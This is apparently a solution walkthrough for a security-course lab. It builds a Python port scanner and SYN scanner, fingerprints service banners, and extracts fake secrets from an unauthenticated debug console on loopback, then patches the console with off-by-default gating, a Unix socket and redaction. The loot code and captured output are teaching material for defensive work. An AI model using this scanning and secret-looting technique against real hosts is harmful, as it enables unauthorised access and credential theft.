# Solution — Lab 02.1 Port scanning and the forgotten debug port

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps and hints first — building the scanner yourself is most of the learning.
>
> **Time to follow along:** 20–30 minutes.
> **Where to run it:** everything runs from `modules/02-networking/labs/port-scan/`. Python 3, stdlib only. The connect scan needs no privileges; the SYN scan needs root (shown below, run as root).

---

## 1. The bug in one paragraph

`vulnerable/services.py` starts three TCP listeners on loopback: a web server (`base+0`), an SSH banner (`base+2`), and — the mistake — a **debug console on `base+7`** that was left on from development (`serve(a.base + 7, Debug)`). The console requires **no authentication**, announces itself ("`DEBUG CONSOLE v0.3 (dev build, no auth)`"), and its `env` command prints the process environment verbatim, including `DB_PASSWORD` and `STRIPE_KEY`. Three conditions make it exploitable: it's **reachable** (a TCP port anyone can connect to), **unauthenticated**, and it has **secrets in reach**. A port scanner finds it, banner-grabbing identifies it, and one `env` command loots it.

---

## 2. Background you need

Read the **Module 02 README** on TCP and scanning. The core mechanism is the TCP three-way handshake and how a `connect()` scan reads it:

```
 OPEN port:    us ── SYN ──▶ target ;  us ◀── SYN/ACK ── target ;  us ── ACK ──▶   connect()=0
 CLOSED port:  us ── SYN ──▶ target ;  us ◀──── RST ───── target                   ECONNREFUSED
 FILTERED:     us ── SYN ──▶ (dropped by firewall) ; ...silence...                 timeout
```

On loopback nothing drops packets, so you only ever see **open** or **closed** — never **filtered**. The scanner uses `connect_ex()`, which returns the errno (0, `ECONNREFUSED`, …) instead of raising, so classification is a cheap integer check. Many protocols (SSH, SMTP, FTP) speak first — a server banner — while HTTP waits for a request, so the scanner nudges it with `HEAD /`.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/02-networking/labs/port-scan
```

### Step 1 — Start the vulnerable host

```bash
python3 vulnerable/services.py --base 18200 &
sleep 0.8
```

It prints `services up on 127.0.0.1:18200,18202,18207`.

### Step 2 — Scan and fingerprint

```bash
python3 exploit/scan.py 127.0.0.1 18200-18260
```

Real output:

```
scanned 61 ports on 127.0.0.1: 3 open, 58 closed
  18200/tcp open   http: Server: nginx/1.24.0
  18202/tcp open   ssh: SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13
  18207/tcp open   debug-console: DEBUG CONSOLE v0.3 (dev build, no auth) - commands: env, quit
```

**What it means.** Three listeners are open. The banners leak product and version (`nginx/1.24.0`, `OpenSSH_9.6p1` — useful for matching known CVEs), and the third listener outright announces it's an unauthenticated debug console. The 58 closed ports each answered with an instant RST.

### Step 3 — SYN scan (root) and compare

```bash
python3 exploit/syn_scan.py 127.0.0.1 18200-18210
```

Real output (run as root):

```
SYN scan 127.0.0.1 18200-18210: open=[18200, 18202, 18207] closed=8 no-reply=0
```

**Under the hood — the difference between the two scans:**

```
 connect() scan (no privileges):        SYN scan (needs root / CAP_NET_RAW):
   us ── SYN ──────▶ target               us ── SYN ──────▶ target
   us ◀── SYN/ACK ── target  OPEN         us ◀── SYN/ACK ── target  OPEN
   us ── ACK ──────▶ target               kernel ── RST ──▶ target  (no socket for the
   (full connection; app accept()s        4-tuple, so the kernel resets: half-open)
    and logs it)                          app accept() NEVER returns → often unlogged
```

The connect scan completes the handshake, so the application's `accept()` fires and it can log the probe. The SYN scan never completes it — the target's `accept()` never returns — so many apps never see it (though the kernel, firewall, and an IDS still can).

### Step 4 — Exploit: loot the console

```bash
python3 exploit/scan.py 127.0.0.1 18200-18260 --loot
```

Real output:

```
scanned 61 ports on 127.0.0.1: 3 open, 58 closed
  18200/tcp open   http: Server: nginx/1.24.0
  18202/tcp open   ssh: SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13
  18207/tcp open   debug-console: DEBUG CONSOLE v0.3 (dev build, no auth) - commands: env, quit
  [loot] DB_PASSWORD=hunter2-prod-7f3a
  [loot] STRIPE_KEY=sk_live_51Hx_lab_fake
EXPLOIT SUCCEEDED: unauthenticated debug console on 18207 leaked secrets
```

The scanner connected to 18207, read the banner, sent `env\nquit\n`, and parsed the production database password and Stripe key out of the reply. Exit code 0.

### Step 5 — Patch and re-run

```bash
kill %1
python3 patched/services.py --base 18200 &
sleep 0.8
python3 exploit/scan.py 127.0.0.1 18200-18260 --loot; echo "rc=$?"
```

Real output:

```
scanned 61 ports on 127.0.0.1: 2 open, 59 closed
  18200/tcp open   http: Server: nginx/1.24.0
  18202/tcp open   ssh: SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13
EXPLOIT FAILED: no exposed debug console / no secrets
rc=1
```

The debug console is gone from the network entirely.

### Step 6 — What happens if someone *does* enable it

```bash
DEBUG_CONSOLE=1 python3 patched/services.py --base 18200 &
sleep 0.8
python3 exploit/scan.py 127.0.0.1 18200-18260 --loot; echo "rc=$?"
```

Real output:

```
scanned 61 ports on 127.0.0.1: 2 open, 59 closed
  18200/tcp open   http: Server: nginx/1.24.0
  18202/tcp open   ssh: SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13
EXPLOIT FAILED: no exposed debug console / no secrets
rc=1
```

And the server log shows the console *did* start — but on a Unix socket, not a TCP port:

```
debug console on unix:/tmp/debug-m35jkw7m/console.sock
services up on 127.0.0.1:18200,18202
```

A network port scanner cannot reach a Unix domain socket. Even enabled, it's invisible to the attacker's scanner.

---

## 4. The exploit, explained line by line

The classifier (`probe` in `exploit/scan.py`) is the whole scanner idea in a few lines:

```python
rc = s.connect_ex((host, port))     # returns errno instead of raising
if rc == 0:
    banner = s.recv(256)            # many protocols talk first (SSH, SMTP, FTP)
    ...                             # HTTP is silent → send "HEAD / HTTP/1.0"
    return port, "open", banner
if rc == errno.ECONNREFUSED:
    return port, "closed", b""
return port, f"filtered({errno.errorcode.get(rc, rc)})", b""   # timeout → firewall
```

Fingerprinting keys off the banner's first bytes:

```python
if b.startswith("SSH-"):   return "ssh: " + b.strip()
if b.startswith("HTTP/"):  return "http: " + <Server header>
if "DEBUG" in b.upper() or "CONSOLE" in b.upper():  return "debug-console: " + ...
```

The actual loot is a trivial protocol conversation — the console has no auth, so there's nothing to defeat:

```python
def loot_debug_console(host, port):
    with socket.create_connection((host, port), timeout=2) as s:
        f = s.makefile("rwb")
        f.readline()            # throw away the banner line
        f.write(b"env\nquit\n") # ask for the environment, then leave
        f.flush()
        data = f.read().decode(errors="replace")
    return [l.strip(" >") for l in data.splitlines() if "=" in l]
```

Then it keeps only lines that look like secrets *and* aren't redacted — which is exactly what the patch exploits in reverse:

```python
secrets = [l for l in lines if any(k in l for k in ("PASSWORD", "KEY", "TOKEN"))
           and "[REDACTED]" not in l]
```

The scan is parallelised with a `ThreadPoolExecutor(max_workers=64)` because it's I/O-bound — 64 workers saturate localhost easily.

---

## 5. The fix, explained

The patch is a **configuration and design** change, not a code fix inside the console logic. Three independent changes, each of which alone would have stopped this scanner:

**(1) Off by default (secure default).** Vulnerable always starts the listener; patched gates it:

```python
# vulnerable:
serve(a.base + 7, Debug)                     # always on

# patched:
if os.environ.get("DEBUG_CONSOLE") == "1":   # production never sets it
    ...
```

**(2) Unix socket in a 0700 directory instead of a TCP port.** Even when enabled it isn't on the network:

```python
d = tempfile.mkdtemp(prefix="debug-")        # directory created 0700
path = os.path.join(d, "console.sock")
srv = socketserver.ThreadingUnixStreamServer(path, Debug)
os.chmod(path, 0o600)                         # only the service's own user may connect
```

A Unix domain socket has no port and is unreachable over TCP/IP; access is decided by filesystem permissions. A remote attacker's scanner has nothing to find.

**(3) Redaction** so that even a local user who reaches the socket gets nothing:

```python
# vulnerable:                                  # patched:
self.wfile.write(f"{k}={APP_ENV[k]}\n")        secret = any(w in k for w in
                                                   ("PASSWORD","KEY","TOKEN","SECRET"))
                                                v = "[REDACTED]" if secret else APP_ENV[k]
                                                self.wfile.write(f"{k}={v}\n".encode())
```

**Why it's defense in depth:** reachability, authentication, and secret exposure are three separate layers. Remove any one and this specific attack fails; removing all three means a slip in one (someone sets `DEBUG_CONSOLE=1` in prod) doesn't hand over the keys.

**What the patch does NOT cover.** A local attacker *already running as the service user* can still connect to the Unix socket when it's enabled — and redaction only hides the four keyword-matched keys, not a secret stored under an innocuous name. Worse, the same local user can read the secrets straight from `/proc/<pid>/environ` regardless of the console (Module 03). The real fix for the secrets themselves is to stop keeping long-lived secrets in the environment at all — use a secrets manager with short-lived, scoped credentials (Module 15).

---

## 6. Verify

```bash
bash test.sh
```

Real output (trimmed with `...`; the SYN-scan lines appear only when run as root, as here):

```
== vulnerable ==
scanned 10 ports on 127.0.0.1: 3 open, 7 closed
  18217/tcp open   debug-console: DEBUG CONSOLE v0.3 (dev build, no auth) - commands: env, quit
  [loot] DB_PASSWORD=hunter2-prod-7f3a
  [loot] STRIPE_KEY=sk_live_51Hx_lab_fake
EXPLOIT SUCCEEDED: unauthenticated debug console on 18217 leaked secrets
SYN scan 127.0.0.1 18210-18219: open=[18210, 18212, 18217] closed=7 no-reply=0
== patched ==
scanned 10 ports on 127.0.0.1: 2 open, 8 closed
  18210/tcp open   http: Server: nginx/1.24.0
  18212/tcp open   ssh: SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13
EXPLOIT FAILED: no exposed debug console / no secrets
SYN scan 127.0.0.1 18210-18219: open=[18210, 18212] closed=8 no-reply=0
PASS
```

Exit code 0. (`test.sh` picks a free 10-port block itself, so the base port varies between runs.)

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Every port shows `closed` | The server isn't up yet | `sleep` after starting it, or use `test.sh`'s `wait_port` loop |
| No ports show `filtered` | Loopback drops nothing; closed ports RST immediately | Expected. To *see* filtered, `iptables -A INPUT -p tcp --dport 18205 -j DROP` (stretch goal 3) |
| `syn_scan.py` prints a permission error | Raw sockets need `CAP_NET_RAW` | Run as root (`sudo`); `test.sh` only runs it when `id -u` is 0 |
| HTTP port shows `unknown (silent)` | The server waited for a request and the recv timed out before the `HEAD` nudge | Increase the probe timeout; HTTP doesn't speak first |
| Patched run still loots | You exported `DEBUG_CONSOLE=1` **and** are confusing it with a TCP listener | The console is a Unix socket when enabled; the network scanner cannot reach it regardless |
| `EXPLOIT FAILED` on vulnerable | Wrong port range (missed `base+7`) | Scan a range that includes `base+7`, e.g. `BASE-BASE+9` |

---

## 8. Check your understanding

<details><summary>1. Why does a connect() scan need no privileges, while a SYN scan needs root?</summary>

`connect()` uses the normal socket API — the kernel does the handshake for you, something any user can do. A SYN scan hand-crafts raw TCP packets and reads raw responses, which requires `CAP_NET_RAW` (root) because raw sockets bypass the kernel's normal TCP stack and could be abused for spoofing.
</details>

<details><summary>2. On a real host, why might a SYN scan evade an application's logs but a connect scan won't?</summary>

A SYN scan never completes the handshake, so the server's `accept()` never returns and the application has no connection to log. A connect scan completes the handshake, so the app accepts a (request-less) connection it can log. Network-layer defenses (firewall, IDS, NetFlow) see both.
</details>

<details><summary>3. The debug console is on 127.0.0.1. Isn't loopback-only already safe?</summary>

No. "Loopback-only" protects against *remote* network attackers, but it's still a TCP port reachable by any local process/user, and in many deployments "localhost" includes other containers or a shared host. The patch goes further: a Unix socket with 0600 perms restricts access to one specific OS user, which a TCP port on 127.0.0.1 does not.
</details>

<details><summary>4. Which single change in the patch stops a remote scanner, and which stops a local user?</summary>

The **Unix socket** (no TCP port) stops the remote scanner — there's nothing on the network to find. The **0600 socket perms** limit a *local* user, and **redaction** limits what even an authorised local user sees. "Off by default" stops the whole thing in production where no one sets the flag.
</details>

<details><summary>5. Why is moving secrets out of environment variables the deeper fix here?</summary>

Because the console is only one of many ways to read a process's environment. Any local user running as the service can read `/proc/<pid>/environ`; environment variables also leak into crash dumps, child processes, and logs. Short-lived, scoped credentials from a secrets manager (Module 15) mean that even a leak is low-value and quickly revoked.
</details>
